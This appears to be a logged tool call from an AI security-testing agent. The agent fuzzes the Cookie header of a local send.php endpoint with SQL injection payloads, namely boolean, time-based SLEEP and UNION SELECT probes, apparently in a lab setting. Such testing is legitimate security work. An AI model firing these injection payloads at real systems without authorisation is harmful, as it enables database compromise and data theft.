# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"content-type":"application/x-www-form-urlencoded","form":{"email":"e@t.com","fullname":"a","phone":"1","subject":"s"},"fuzztag":true,"headers":{"Cookie":"{{params(p)}}","X-Real-IP":"1.2.3.4"},"max-body-size":60,"max-requests":8,"method":"POST","redirect-times":0,"timeout":25,"url":"http://127.0.0.1:33084/send.php","variables":{"p":["PHPSESSID=abc123","PHPSESSID=abc123'","PHPSESSID=abc' AND '1'='1","PHPSESSID=abc' AND '1'='2","PHPSESSID=abc' AND SLEEP(3)-- -","fullname=a' AND SLEEP(3)-- -","user=a' UNION SELECT 1,2,3,4-- -","a'||(SELECT SLEEP(3))||'"]}},"identifier":"probe_cookie_injection"}
```

